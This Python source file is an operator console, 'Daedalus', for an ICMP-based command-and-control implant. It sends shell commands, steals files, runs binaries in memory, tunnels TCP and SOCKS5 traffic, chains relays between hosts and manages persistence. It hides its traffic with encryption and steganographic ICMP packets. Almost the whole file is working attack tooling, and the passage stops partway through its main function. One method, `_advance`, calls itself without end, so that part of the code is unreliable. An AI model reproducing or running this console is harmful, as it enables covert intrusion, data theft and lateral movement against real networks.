#!/usr/bin/env python3
"""
Daedalus — Icarus ICMP C2 console

Usage:
    sudo python3 daedalus.py <target> -k <key>                     (interactive)
    sudo python3 daedalus.py <target> -k <key> -m ghost             (ghost mode)
    sudo python3 daedalus.py <target> -k <key> exec <command>       (one-shot)
    sudo python3 daedalus.py <target> -k <key> upload <l> <r>       (upload file)
    sudo python3 daedalus.py <target> -k <key> download <r> <l>     (download file)

For authorized penetration testing only.
"""

import argparse
import hashlib
import hmac as _hmac
import os
import random
import secrets
import select
import socket
import struct
import sys
import time
import zlib

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.backends import default_backend

# ── ANSI ─────────────────────────────────────────────────────────

class C:
    R   = '\033[0m'
    RED = '\033[91m'
    GRN = '\033[92m'
    YEL = '\033[93m'
    BLU = '\033[94m'
    CYN = '\033[96m'
    DIM = '\033[2m'
    B   = '\033[1m'

def _ok(msg):   print(f"  {C.GRN}+{C.R} {msg}")
def _err(msg):  print(f"  {C.RED}-{C.R} {msg}", file=sys.stderr)
def _info(msg): print(f"  {C.BLU}*{C.R} {msg}", file=sys.stderr)

# ── Protocol constants ───────────────────────────────────────────

KDF_ITERATIONS = 600000
FRAME_SIZE = 12
FRAME_DATA_MAX = 10
CRYPTO_OVERHEAD = 16 + 12 + 16
OUTBUF_MAX = 65536

VERB_CMD_CHUNK    = ord('E')
VERB_CMD_RUN      = ord('R')
VERB_CMD_POLL     = ord('P')
VERB_CMD_SLEEP    = ord('S')
VERB_CMD_WAKE     = ord('W')
VERB_CMD_DOWNLOAD = ord('D')
VERB_CMD_UPLOAD   = ord('U')
VERB_CMD_UPLOAD_END = ord('X')
VERB_CMD_KILL     = ord('K')
VERB_CMD_HELLO    = ord('H')
VERB_CMD_ACTIVATE = ord('A')
VERB_CMD_MEMEXEC  = ord('M')
VERB_CMD_TUNNEL   = ord('T')
VERB_CMD_FORWARD  = ord('F')
VERB_CMD_TCLOSE   = ord('C')
VERB_CMD_RELAY    = ord('Y')
VERB_CMD_UNRELAY  = ord('Z')
VERB_CMD_NONCE    = ord('N')

VERB_RPL_ACK  = 0x80
VERB_RPL_DATA = 0x81
VERB_RPL_EOF  = 0x82
VERB_RPL_IDLE = 0x83
VERB_RPL_ERR  = 0x84

STEGO_PAYLOAD_SIZE = 56
STEGO_DATA_PER_PKT = 8
STEGO_PAT_LEN = 40
STEGO_LSB_POSITIONS = 32
STEGO_ID_DATA_BYTES = 2  # extra bytes in ICMP ID on output path

STEGO_FT_DATA   = 0
STEGO_FT_EOF    = 1
STEGO_FT_CMD    = 2
STEGO_FT_STATUS = 3

SYSINFO_CMD = "uname -snrm && id && ip -4 -o addr show scope global 2>/dev/null | awk '{print $2,$4}'"

# ── Crypto ───────────────────────────────────────────────────────

def derive_key(password: str, salt: bytes) -> bytes:
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(), length=32, salt=salt,
        iterations=KDF_ITERATIONS, backend=default_backend(),
    )
    return kdf.derive(password.encode())


def aes_gcm_encrypt(plaintext: bytes, password: str, session_key: bytes = None) -> bytes:
    salt = secrets.token_bytes(16)
    key = session_key if session_key else derive_key(password, salt)
    iv = secrets.token_bytes(12)
    enc = Cipher(algorithms.AES(key), modes.GCM(iv), backend=default_backend()).encryptor()
    ct = enc.update(plaintext) + enc.finalize()
    return salt + iv + ct + enc.tag


def aes_gcm_decrypt(data: bytes, password: str, session_key: bytes = None) -> bytes | None:
    if len(data) < CRYPTO_OVERHEAD + 1:
        return None
    salt, iv, tag = data[:16], data[16:28], data[-16:]
    ct = data[28:-16]
    key = session_key if session_key else derive_key(password, salt)
    try:
        dec = Cipher(algorithms.AES(key), modes.GCM(iv, tag), backend=default_backend()).decryptor()
        return dec.update(ct) + dec.finalize()
    except Exception:
        return None


# ── ICMP helpers ─────────────────────────────────────────────────

def icmp_checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b'\x00'
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i + 1] << 8) + data[i]
        s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def build_frame(verb: int, data: bytes = b'') -> bytes:
    dlen = min(len(data), FRAME_DATA_MAX)
    frame = bytes([verb, dlen]) + data[:dlen]
    pad_len = FRAME_SIZE - len(frame)
    if pad_len > 0:
        frame += secrets.token_bytes(pad_len)
    return frame


# ── Ghost stego (LSB-2 + keystream) ─────────────────────────────

def djb2(s: str) -> int:
    h = 5381
    for c in s.encode():
        h = ((h * 33) + c) & 0xFFFFFFFF
    return h


def stego_id_from_key(key: str) -> int:
    sid = djb2(key) & 0xFFFF
    return sid if sid != 0 else 1


def stego_positions(stego_id: int, seq: int) -> list[int]:
    rng = (stego_id ^ ((seq * 2654435761) & 0xFFFFFFFF)) & 0xFFFFFFFF
    used = set()
    positions = []
    for _ in range(STEGO_LSB_POSITIONS):
        rng = (rng * 1103515245 + 12345) & 0xFFFFFFFF
        p = (rng >> 16) % STEGO_PAT_LEN
        while p in used:
            p = (p + 1) % STEGO_PAT_LEN
        used.add(p)
        positions.append(p)
    return positions


def stego_keystream(stego_id: int, seq: int) -> list[int]:
    rng = (stego_id ^ ((seq * 1664525) & 0xFFFFFFFF) ^ 0xDEADBEEF) & 0xFFFFFFFF
    ks = []
    for _ in range(STEGO_LSB_POSITIONS):
        rng = (rng * 1103515245 + 12345) & 0xFFFFFFFF
        ks.append((rng >> 16) & 0x03)
    return ks


def stego_encode_payload(frame_type: int, data: bytes, stego_id: int, seq: int) -> bytes:
    tv = time.time()
    tv_sec = int(tv)
    tv_usec = int((tv - tv_sec) * 1_000_000)
    tv_usec = (tv_usec & ~0x03) | (frame_type & 0x03)

    payload = bytearray(STEGO_PAYLOAD_SIZE)
    struct.pack_into('<q', payload, 0, tv_sec)
    struct.pack_into('<q', payload, 8, tv_usec)
    for i in range(STEGO_PAT_LEN):
        payload[16 + i] = 0x10 + i

    positions = stego_positions(stego_id, seq)
    ks = stego_keystream(stego_id, seq)
    for i in range(STEGO_DATA_PER_PKT):
        byte = data[i] if i < len(data) else 0
        for j in range(4):
            idx = i * 4 + j
            bits = ((byte >> (6 - 2 * j)) & 0x03) ^ ks[idx]
            payload[16 + positions[idx]] = (payload[16 + positions[idx]] & 0xFC) | bits

    return bytes(payload)


def stego_decode_payload(payload: bytes, stego_id: int, seq: int) -> tuple[int, bytes]:
    tv_usec = struct.unpack_from('<q', payload, 8)[0]
    frame_type = tv_usec & 0x03
    positions = stego_positions(stego_id, seq)
    ks = stego_keystream(stego_id, seq)
    data = bytearray(STEGO_DATA_PER_PKT)
    for i in range(STEGO_DATA_PER_PKT):
        byte = 0
        for j in range(4):
            idx = i * 4 + j
            bits = (payload[16 + positions[idx]] & 0x03) ^ ks[idx]
            byte |= bits << (6 - 2 * j)
        data[i] = byte
    return frame_type, bytes(data)


def build_stego_icmp(payload: bytes, stego_id: int, seq: int) -> bytes:
    hdr = bytearray(8)
    hdr[0] = 8
    struct.pack_into('!H', hdr, 4, stego_id)
    struct.pack_into('!H', hdr, 6, seq)
    pkt = bytes(hdr) + payload
    ck = icmp_checksum(pkt)
    hdr[2:4] = struct.pack('<H', ck)
    return bytes(hdr) + payload


# ── Progress bar ─────────────────────────────────────────────────

def _progress(current: int, total: int, label: str = ""):
    if total <= 0:
        return
    pct = min(current * 100 // total, 100)
    w = 30
    filled = w * current // total if current < total else w
    bar = '#' * filled + '-' * (w - filled)
    print(f"\r  {C.DIM}{label} [{bar}] {pct}% ({current}/{total}){C.R}", end='', flush=True)


# ── Console class ────────────────────────────────────────────────

class Console:
    def __init__(self, sock: socket.socket, target: str, key: str, mode: str):
        self.sock = sock
        self.target = target
        self.key = key
        self.mode = mode
        self.seq = 1
        self.icmp_id = os.getpid() & 0xFFFF
        self.stego_id = stego_id_from_key(key)
        self._dormant = False
        self._session_key = None
        self._key_epoch = 0
        self._relay_stack = []
        self._rtt_ema = 1.0  # adaptive Poisson lambda (seconds)

    # ── Crypto dispatch ──

    def _encrypt(self, plaintext: bytes) -> bytes:
        return aes_gcm_encrypt(plaintext, self.key, self._session_key)

    def _decrypt(self, data: bytes) -> bytes | None:
        return aes_gcm_decrypt(data, self.key, self._session_key)

    _KEY_ROTATION_INTERVAL = 256

    def _advance(self) -> None:
        self._advance()
        if not self._session_key:
            return
        self._key_epoch += 1
        if self._key_epoch % self._KEY_ROTATION_INTERVAL == 0:
            epoch_bytes = self._key_epoch.to_bytes(4, 'big')
            self._session_key = hashlib.sha256(self._session_key + epoch_bytes).digest()

    # ── Low-level transport ──

    def _fast_send_recv(self, payload: bytes, timeout: float = 5.0) -> bytes | None:
        hdr = struct.pack("!BBHHH", 8, 0, 0, self.icmp_id, self.seq)
        chk = icmp_checksum(hdr + payload)
        hdr = struct.pack("!BBHHH", 8, 0, socket.htons(chk), self.icmp_id, self.seq)
        self.sock.sendto(hdr + payload, (self.target, 0))

        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            ready, _, _ = select.select([self.sock], [], [], remaining)
            if not ready:
                break
            try:
                data, _ = self.sock.recvfrom(1500)
            except OSError:
                continue
            if len(data) < 20:
                continue
            ip_ihl = (data[0] & 0x0F) * 4
            icmp_data = data[ip_ihl:]
            if len(icmp_data) < 8 or icmp_data[0] != 0:
                continue
            r_id = struct.unpack('!H', icmp_data[4:6])[0]
            r_seq = struct.unpack('!H', icmp_data[6:8])[0]
            if r_id == self.icmp_id and r_seq == self.seq:
                return icmp_data[8:]
        return None

    def _ghost_send(self, frame_type: int, data: bytes, timeout: float = 5.0) -> bool:
        payload = stego_encode_payload(frame_type, data, self.stego_id, self.seq)
        pkt = build_stego_icmp(payload, self.stego_id, self.seq)
        t0 = time.monotonic()
        self.sock.sendto(pkt, (self.target, 0))

        deadline = t0 + timeout
        while time.monotonic() < deadline:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            ready, _, _ = select.select([self.sock], [], [], remaining)
            if not ready:
                break
            try:
                raw, _ = self.sock.recvfrom(1500)
            except OSError:
                continue
            if len(raw) < 28:
                continue
            ip_ihl = (raw[0] & 0x0F) * 4
            icmp_data = raw[ip_ihl:]
            if len(icmp_data) < 8 or icmp_data[0] != 0:
                continue
            r_id = struct.unpack('!H', icmp_data[4:6])[0]
            r_seq = struct.unpack('!H', icmp_data[6:8])[0]
            if r_id == self.stego_id and r_seq == self.seq:
                rtt = time.monotonic() - t0
                self._rtt_ema = self._rtt_ema * 0.7 + rtt * 0.3
                return True
        return False

    def _ghost_recv_output(self, timeout: float = 30.0) -> bytes:
        output = bytearray()
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            ready, _, _ = select.select([self.sock], [], [], min(remaining, 2.0))
            if not ready:
                continue
            try:
                raw, _ = self.sock.recvfrom(1500)
            except OSError:
                continue
            if len(raw) < 28:
                continue
            ip_ihl = (raw[0] & 0x0F) * 4
            icmp_data = raw[ip_ihl:]
            if len(icmp_data) < 8 + STEGO_PAYLOAD_SIZE or icmp_data[0] != 8:
                continue
            if socket.inet_ntoa(raw[12:16]) != self.target:
                continue
            r_id = struct.unpack('!H', icmp_data[4:6])[0]
            r_seq = struct.unpack('!H', icmp_data[6:8])[0]
            ft, data = stego_decode_payload(icmp_data[8:8 + STEGO_PAYLOAD_SIZE], self.stego_id, r_seq)
            id_bytes = struct.pack('!H', r_id)
            if ft == STEGO_FT_DATA:
                output.extend(data)
                output.extend(id_bytes)
                deadline = time.monotonic() + timeout
            elif ft == STEGO_FT_EOF:
                output.extend(data.rstrip(b'\x00'))
                output.extend(bytes(b for b in id_bytes if b != 0))
                break
        return bytes(output)

    # ── Mid-level protocol ──

    def _jitter(self):
        lam = max(0.3, self._rtt_ema)
        delay = random.expovariate(1.0 / lam)
        delay = max(lam * 0.3, min(delay, lam * 4.0))
        if random.random() < 0.05:
            delay += lam + random.uniform(0.0, lam * 2.0)
        time.sleep(delay)

    def send_chunks(self, data: bytes, label: str = "") -> bool:
        total = len(data)
        sent = 0
        if self.mode == "ghost":
            for i in range(0, total, STEGO_DATA_PER_PKT):
                chunk = data[i:i + STEGO_DATA_PER_PKT].ljust(STEGO_DATA_PER_PKT, b'\x00')
                if not self._ghost_send(STEGO_FT_DATA, chunk):
                    return False
                sent = min(i + STEGO_DATA_PER_PKT, total)
                if label:
                    _progress(sent, total, label)
                self._advance()
                self._jitter()
        else:
            for i in range(0, total, FRAME_DATA_MAX):
                chunk = data[i:i + FRAME_DATA_MAX]
                payload = self._encrypt(build_frame(VERB_CMD_CHUNK, chunk))
                reply = self._fast_send_recv(payload)
                if reply is None:
                    return False
                pt = self._decrypt(reply)
                if pt is None or pt[0] != VERB_RPL_ACK:
                    return False
                sent = min(i + FRAME_DATA_MAX, total)
                if label:
                    _progress(sent, total, label)
                self._advance()
                self._jitter()
        if label:
            print()
        return True

    def send_cmd(self, cmd_byte: int, data: bytes = b'') -> bool:
        if self.mode == "ghost":
            payload = bytes([cmd_byte]) + data[:3].ljust(3, b'\x00')
            ok = self._ghost_send(STEGO_FT_CMD, payload)
            self._advance()
            return ok
        else:
            payload = self._encrypt(build_frame(cmd_byte, data))
            reply = self._fast_send_recv(payload)
            self._advance()
            if reply is None:
                return False
            pt = self._decrypt(reply)
            return pt is not None and pt[0] == VERB_RPL_ACK

    def recv_output(self) -> bytes:
        if self.mode == "ghost":
            return self._ghost_recv_output()
        output = bytearray()
        idle_count = 0
        while True:
            payload = self._encrypt(build_frame(VERB_CMD_POLL))
            reply = self._fast_send_recv(payload)
            if reply is None:
                break
            pt = self._decrypt(reply)
            if pt is None or len(pt) < 2:
                break
            verb, dlen = pt[0], pt[1]
            if dlen > FRAME_DATA_MAX:
                dlen = FRAME_DATA_MAX
            chunk = pt[2:2 + dlen]
            if verb == VERB_RPL_DATA:
                output.extend(chunk)
                idle_count = 0
            elif verb == VERB_RPL_EOF:
                output.extend(chunk)
                break
            elif verb == VERB_RPL_IDLE:
                idle_count += 1
                if idle_count >= 3:
                    break
            elif verb == VERB_RPL_ERR:
                break
            else:
                break
            self._advance()
            time.sleep(1)
        return bytes(output)

    # ── ECDH handshake ──

    def handshake(self) -> bool:
        if self.mode != "fast":
            return True
        if not self.send_cmd(VERB_CMD_NONCE):
            _err("Handshake: nonce request failed"); return False
        time.sleep(1)
        nonce = self.recv_output()
        if len(nonce) < 8:
            _err(f"Handshake: bad nonce ({len(nonce)}B)"); return False
        nonce = nonce[:8]
        mac = _hmac.new(self.key.encode(), nonce, hashlib.sha256).digest()[:8]
        privkey = X25519PrivateKey.generate()
        pubkey = privkey.public_key().public_bytes_raw()
        if not self.send_chunks(pubkey + mac):
            _err("Handshake: send pubkey failed"); return False
        if not self.send_cmd(VERB_CMD_HELLO):
            _err("Handshake: HELLO failed"); return False
        time.sleep(1)
        peer_pub = self.recv_output()
        if len(peer_pub) != 32:
            _err(f"Handshake: bad pubkey ({len(peer_pub)}B)"); return False
        shared = privkey.exchange(X25519PublicKey.from_public_bytes(peer_pub))
        session_key = hashlib.sha256(shared + b"icarus-session").digest()
        payload = aes_gcm_encrypt(build_frame(VERB_CMD_ACTIVATE), self.key)
        reply = self._fast_send_recv(payload)
        self._advance()
        if reply is None:
            _err("Handshake: activate no reply"); return False
        pt = aes_gcm_decrypt(reply, self.key, session_key=session_key)
        if pt is None:
            pt = aes_gcm_decrypt(reply, self.key)
        if pt is None or pt[0] != VERB_RPL_ACK:
            _err("Handshake: activate failed"); return False
        self._session_key = session_key
        self._key_epoch = 0
        _ok("ECDH session established (forward secrecy)")
        return True

    # ── High-level commands ──

    def exec_cmd(self, command: str) -> None:
        if not self.send_chunks(command.encode()):
            _err("Send failed")
            return
        if not self.send_cmd(VERB_CMD_RUN):
            _err("Run failed")
            return
        time.sleep(1)
        output = self.recv_output()
        if output:
            sys.stdout.buffer.write(output)
            if output[-1:] != b'\n':
                sys.stdout.buffer.write(b'\n')
            sys.stdout.buffer.flush()

    def download(self, remote_path: str, local_path: str) -> None:
        _info(f"{remote_path} -> {local_path}")
        if not self.send_chunks(remote_path.encode()):
            _err("Send path failed")
            return
        if not self.send_cmd(VERB_CMD_DOWNLOAD):
            _err("Download command failed")
            return
        time.sleep(1)
        raw = self.recv_output()
        if not raw:
            _err("No data received")
            return
        try:
            data = zlib.decompress(raw)
        except zlib.error:
            data = raw
        with open(local_path, 'wb') as f:
            f.write(data)
        _ok(f"{len(data)} bytes written ({len(raw)} compressed)")

    def upload(self, local_path: str, remote_path: str) -> None:
        try:
            with open(local_path, 'rb') as f:
                raw = f.read(OUTBUF_MAX)
        except (OSError, IOError) as e:
            _err(str(e))
            return
        orig_size = len(raw)
        compressed = zlib.compress(raw)
        ratio = len(compressed) * 100 // orig_size if orig_size else 100
        _info(f"{local_path} ({orig_size}B -> {len(compressed)}B, {ratio}%) -> {remote_path}")
        if not self.send_chunks(remote_path.encode()):
            _err("Send path failed")
            return
        size_data = struct.pack('<H', orig_size)
        if not self.send_cmd(VERB_CMD_UPLOAD, size_data):
            _err("Upload start failed")
            return
        self._jitter()
        if not self.send_chunks(compressed, label="upload"):
            _err("Send data failed")
            return
        if not self.send_cmd(VERB_CMD_UPLOAD_END):
            _err("Upload end failed")
            return
        _ok(f"Uploaded {orig_size} bytes")

    def do_sleep(self) -> None:
        if self.send_cmd(VERB_CMD_SLEEP):
            self._dormant = True
            _ok("Implant sleeping")
        else:
            _err("No response")

    def do_wake(self) -> None:
        if self.send_cmd(VERB_CMD_WAKE):
            self._dormant = False
            _ok("Implant awake")
        else:
            _err("No response")

    def do_sysinfo(self) -> None:
        self.exec_cmd(SYSINFO_CMD)

    def do_selfdestruct(self) -> None:
        if self.send_cmd(VERB_CMD_KILL):
            _ok("Self-destruct ACK — implant wiped")
        else:
            _err("No response")

    def do_persist(self, on: bool) -> None:
        if on:
            self.exec_cmd("test -f /var/lib/.sysmond-remote && echo '[persist] already active' || echo '[persist] not found'")
        else:
            self.exec_cmd("rm -f /var/lib/.sysmond-remote /etc/cron.d/.sysmond-remote 2>/dev/null && echo '[persist] removed'")

    def do_memexec(self, local_path: str) -> None:
        try:
            with open(local_path, 'rb') as f:
                raw = f.read(OUTBUF_MAX)
        except (OSError, IOError) as e:
            _err(str(e)); return
        compressed = zlib.compress(raw)
        ratio = len(compressed) * 100 // len(raw) if raw else 100
        _info(f"{local_path} ({len(raw)}B -> {len(compressed)}B, {ratio}%) -> memfd")
        if not self.send_chunks(b"-"):
            _err("Send path failed"); return
        if not self.send_cmd(VERB_CMD_UPLOAD, struct.pack('<H', len(raw))):
            _err("Upload start failed"); return
        self._jitter()
        if not self.send_chunks(compressed, label="memexec"):
            _err("Send binary failed"); return
        if not self.send_cmd(VERB_CMD_MEMEXEC):
            _err("Memexec failed"); return
        time.sleep(2)
        output = self.recv_output()
        if output:
            sys.stdout.buffer.write(output)
            if output[-1:] != b'\n':
                sys.stdout.buffer.write(b'\n')
            sys.stdout.buffer.flush()
        else:
            _ok("Executed (no output)")

    def _tunnel_open(self, dest: str) -> int:
        if not self.send_chunks(dest.encode()):
            _err("Send destination failed"); return -1
        payload = self._encrypt(build_frame(VERB_CMD_TUNNEL))
        reply = self._fast_send_recv(payload)
        self._advance()
        if reply is None:
            _err("Tunnel: no reply"); return -1
        pt = self._decrypt(reply)
        if pt is None or pt[0] != VERB_RPL_ACK or pt[1] < 1:
            _err("Tunnel open failed"); return -1
        return pt[2]

    def do_tunnel(self, dest: str, local_port: int) -> None:
        if self.mode != "fast":
            _err("Tunnel requires fast mode"); return
        ch = self._tunnel_open(dest)
        if ch < 0:
            return

        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind(('127.0.0.1', local_port))
        except OSError as e:
            _err(f"Bind failed: {e}"); return
        srv.listen(1)
        srv.settimeout(60)
        _ok(f"Tunnel[{ch}] open: 127.0.0.1:{local_port} -> {dest}")
        _info("Waiting for TCP client... (Ctrl+C to close)")

        conn = None
        try:
            conn, addr = srv.accept()
            _ok(f"Client {addr[0]}:{addr[1]}")
            self._tunnel_relay(ch, conn)
        except socket.timeout:
            _info("No client connected (timeout)")
        except KeyboardInterrupt:
            pass
        finally:
            try:
                p = self._encrypt(build_frame(VERB_CMD_TCLOSE, bytes([ch])))
                self._fast_send_recv(p)
                self._advance()
            except Exception:
                pass
            if conn:
                try: conn.close()
                except Exception: pass
            srv.close()
            _info(f"Tunnel[{ch}] closed")

    def _tunnel_relay(self, ch: int, conn: socket.socket) -> None:
        ch_byte = bytes([ch])
        conn.setblocking(False)
        idle = 0
        while True:
            to_send = b''
            try:
                to_send = conn.recv(FRAME_DATA_MAX - 1)
                if to_send == b'':
                    break
            except BlockingIOError:
                pass
            fwd_data = ch_byte + to_send
            payload = self._encrypt(build_frame(VERB_CMD_FORWARD, fwd_data))
            reply = self._fast_send_recv(payload, timeout=3.0)
            self._advance()
            if reply is None:
                break
            pt = self._decrypt(reply)
            if pt is None:
                break
            verb, dlen = pt[0], min(pt[1], FRAME_DATA_MAX)
            if verb == VERB_RPL_DATA and dlen > 1:
                conn.sendall(pt[3:2 + dlen])
                idle = 0
            elif verb == VERB_RPL_EOF:
                break
            elif verb == VERB_RPL_ERR:
                break
            else:
                idle += 1
                if idle > 120:
                    break
            self._jitter()

    def _socks5_handshake(self, conn: socket.socket) -> str | None:
        conn.settimeout(5)
        try:
            hdr = conn.recv(2)
            if len(hdr) < 2 or hdr[0] != 0x05:
                return None
            nmethods = hdr[1]
            conn.recv(nmethods)
            conn.sendall(b'\x05\x00')
            req = conn.recv(4)
            if len(req) < 4 or req[0] != 0x05 or req[1] != 0x01:
                conn.sendall(b'\x05\x07\x00\x01' + b'\x00' * 6)
                return None
            atype = req[3]
            if atype == 0x01:
                raw = conn.recv(4)
                host = socket.inet_ntoa(raw)
            elif atype == 0x03:
                dl = conn.recv(1)[0]
                host = conn.recv(dl).decode()
            else:
                conn.sendall(b'\x05\x08\x00\x01' + b'\x00' * 6)
                return None
            port_raw = conn.recv(2)
            port = struct.unpack('!H', port_raw)[0]
            conn.sendall(b'\x05\x00\x00\x01' + b'\x00' * 4 + port_raw)
            return f"{host}:{port}"
        except Exception:
            return None

    def do_socks(self, local_port: int) -> None:
        if self.mode != "fast":
            _err("SOCKS requires fast mode"); return
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind(('127.0.0.1', local_port))
        except OSError as e:
            _err(f"Bind failed: {e}"); return
        srv.listen(4)
        srv.settimeout(1)
        _ok(f"SOCKS5 proxy on 127.0.0.1:{local_port}")
        _info("Ctrl+C to stop")

        try:
            while True:
                try:
                    conn, addr = srv.accept()
                except socket.timeout:
                    continue
                dest = self._socks5_handshake(conn)
                if not dest:
                    conn.close(); continue
                _ok(f"SOCKS5 -> {dest}")
                ch = self._tunnel_open(dest)
                if ch < 0:
                    conn.close(); continue
                try:
                    self._tunnel_relay(ch, conn)
                finally:
                    try:
                        p = self._encrypt(build_frame(VERB_CMD_TCLOSE, bytes([ch])))
                        self._fast_send_recv(p)
                        self._advance()
                    except Exception:
                        pass
                    conn.close()
        except KeyboardInterrupt:
            pass
        finally:
            srv.close()
            _info("SOCKS5 proxy stopped")

    def do_relay(self, target_ip: str) -> None:
        if self.mode != "fast":
            _err("Relay requires fast mode"); return
        if not self.send_chunks(target_ip.encode()):
            _err("Send target failed"); return
        payload = self._encrypt(build_frame(VERB_CMD_RELAY))
        reply = self._fast_send_recv(payload)
        self._advance()
        if reply is None:
            _err("Relay: no reply"); return
        pt = self._decrypt(reply)
        if pt is None or pt[0] != VERB_RPL_ACK or pt[1] < 2:
            _err("Relay setup failed"); return
        relay_id = (pt[2] << 8) | pt[3]
        self._relay_stack.append({
            'icmp_id': self.icmp_id,
            'session_key': self._session_key,
            'key_epoch': self._key_epoch,
        })
        self.icmp_id = relay_id
        self._session_key = None
        self._key_epoch = 0
        depth = len(self._relay_stack)
        _ok(f"Relay[{depth}] active -> {target_ip} (id=0x{relay_id:04x})")
        _info("Running ECDH handshake with relay target...")
        self.handshake()

    def do_unrelay(self) -> None:
        if not self._relay_stack:
            _err("No relay active"); return
        prev = self._relay_stack.pop()
        self.icmp_id = prev['icmp_id']
        self._session_key = prev['session_key']
        self._key_epoch = prev['key_epoch']
        payload = self._encrypt(build_frame(VERB_CMD_UNRELAY))
        self._fast_send_recv(payload)
        self._advance()
        depth = len(self._relay_stack)
        _ok(f"Relay stopped (depth={depth})")

    # ── Status line ──

    def _status(self) -> str:
        mode_tag = f"ghost:0x{self.stego_id:04x}" if self.mode == "ghost" else "fast"
        if self._session_key:
            mode_tag += "+ecdh"
        if self._relay_stack:
            mode_tag += f"+relay×{len(self._relay_stack)}"
        state = f"{C.RED}dormant{C.R}" if self._dormant else f"{C.GRN}active{C.R}"
        return f"{C.DIM}[{C.R}{self.target} {C.DIM}|{C.R} {mode_tag} {C.DIM}|{C.R} {state} {C.DIM}| seq:{self.seq}]{C.R}"

    # ── Interactive loop ──

    def interactive(self) -> None:
        mode_tag = f"ghost:0x{self.stego_id:04x}" if self.mode == "ghost" else "fast"
        print(f"\n  {C.B}Daedalus{C.R} — {self.target} [{C.CYN}{mode_tag}{C.R}]")
        print(f"  Type {C.DIM}help{C.R} for commands\n")

        self.handshake()

        try:
            import readline
            CMDS = ['upload', 'download', 'memexec', 'tunnel', 'socks', 'relay',
                     'unrelay', 'sleep', 'wake', 'exit', 'quit', 'help',
                     'sysinfo', 'selfdestruct', 'persist']
            def _completer(text, state):
                matches = [c + ' ' for c in CMDS if c.startswith(text)]
                return matches[state] if state < len(matches) else None
            readline.set_completer(_completer)
            readline.parse_and_bind('tab: complete')
        except ImportError:
            pass

        while True:
            try:
                cmd = input(f"  {self._status()} {C.B}icarus>{C.R} ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break
            if not cmd:
                continue
            if cmd in ("exit", "quit"):
                break
            elif cmd == "sleep":
                self.do_sleep()
            elif cmd == "wake":
                self.do_wake()
            elif cmd == "sysinfo":
                self.do_sysinfo()
            elif cmd == "selfdestruct":
                try:
                    confirm = input(f"  {C.RED}Confirm self-destruct? (yes/no):{C.R} ").strip()
                except (EOFError, KeyboardInterrupt):
                    print()
                    continue
                if confirm == "yes":
                    self.do_selfdestruct()
                    break
                else:
                    _info("Cancelled")
            elif cmd == "persist on":
                self.do_persist(True)
            elif cmd == "persist off":
                self.do_persist(False)
            elif cmd.startswith("upload "):
                parts = cmd.split(None, 2)
                if len(parts) != 3:
                    print("  Usage: upload <local_path> <remote_path>")
                else:
                    self.upload(parts[1], parts[2])
            elif cmd.startswith("download "):
                parts = cmd.split(None, 2)
                if len(parts) != 3:
                    print("  Usage: download <remote_path> <local_path>")
                else:
                    self.download(parts[1], parts[2])
            elif cmd.startswith("memexec "):
                parts = cmd.split(None, 1)
                if len(parts) != 2:
                    print("  Usage: memexec <local_binary>")
                else:
                    self.do_memexec(parts[1])
            elif cmd.startswith("tunnel "):
                parts = cmd.split()
                if len(parts) != 3:
                    print("  Usage: tunnel <host:port> <local_port>")
                else:
                    try:
                        self.do_tunnel(parts[1], int(parts[2]))
                    except ValueError:
                        _err("Invalid port")
            elif cmd.startswith("socks "):
                parts = cmd.split()
                if len(parts) != 2:
                    print("  Usage: socks <local_port>")
                else:
                    try:
                        self.do_socks(int(parts[1]))
                    except ValueError:
                        _err("Invalid port")
            elif cmd.startswith("relay "):
                parts = cmd.split()
                if len(parts) != 2:
                    print("  Usage: relay <target_ip>")
                else:
                    self.do_relay(parts[1])
            elif cmd == "unrelay":
                self.do_unrelay()
            elif cmd == "help":
                print(f"  {C.B}Shell{C.R}")
                print(f"    {C.CYN}<command>{C.R}                  Execute shell command")
                print(f"    {C.CYN}sysinfo{C.R}                   Quick system survey")
                print(f"  {C.B}File transfer{C.R} {C.DIM}(zlib compressed){C.R}")
                print(f"    {C.CYN}upload <local> <remote>{C.R}   Upload file to target")
                print(f"    {C.CYN}download <remote> <local>{C.R} Download file from target")
                print(f"    {C.CYN}memexec <local_binary>{C.R}    Execute binary in-memory (no disk)")
                print(f"    {C.CYN}tunnel <h:p> <lport>{C.R}     TCP relay via ICMP (fast mode)")
                print(f"    {C.CYN}socks <lport>{C.R}             SOCKS5 proxy via ICMP (proxychains)")
                print(f"  {C.B}Mesh{C.R}")
                print(f"    {C.CYN}relay <target_ip>{C.R}         Relay through this implant to target")
                print(f"    {C.CYN}unrelay{C.R}                   Stop relay, return to direct control")
                print(f"  {C.B}Control{C.R}")
                print(f"    {C.CYN}sleep{C.R} / {C.CYN}wake{C.R}             Dormant mode toggle")
                print(f"    {C.CYN}persist on{C.R} / {C.CYN}off{C.R}         Check/remove persistence")
                print(f"    {C.CYN}selfdestruct{C.R}              Wipe implant + persistence")
                print(f"    {C.CYN}exit{C.R}                      Quit console")
            else:
                self.exec_cmd(cmd)


# ── Main ──────────────────────────────────────────────────────────

def main() -> None:
    ap = argparse.ArgumentParser(
        description="Daedalus - Icarus ICMP C2 console",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("target", help="Target IP")
    ap.add_argument("-k", "--key", required=True, help="Pre-shared key")
    ap.add_argument("-m", "--mode", choices=["fast", "ghost"], default="fast",
                    help="Transport mode (default: fast)")

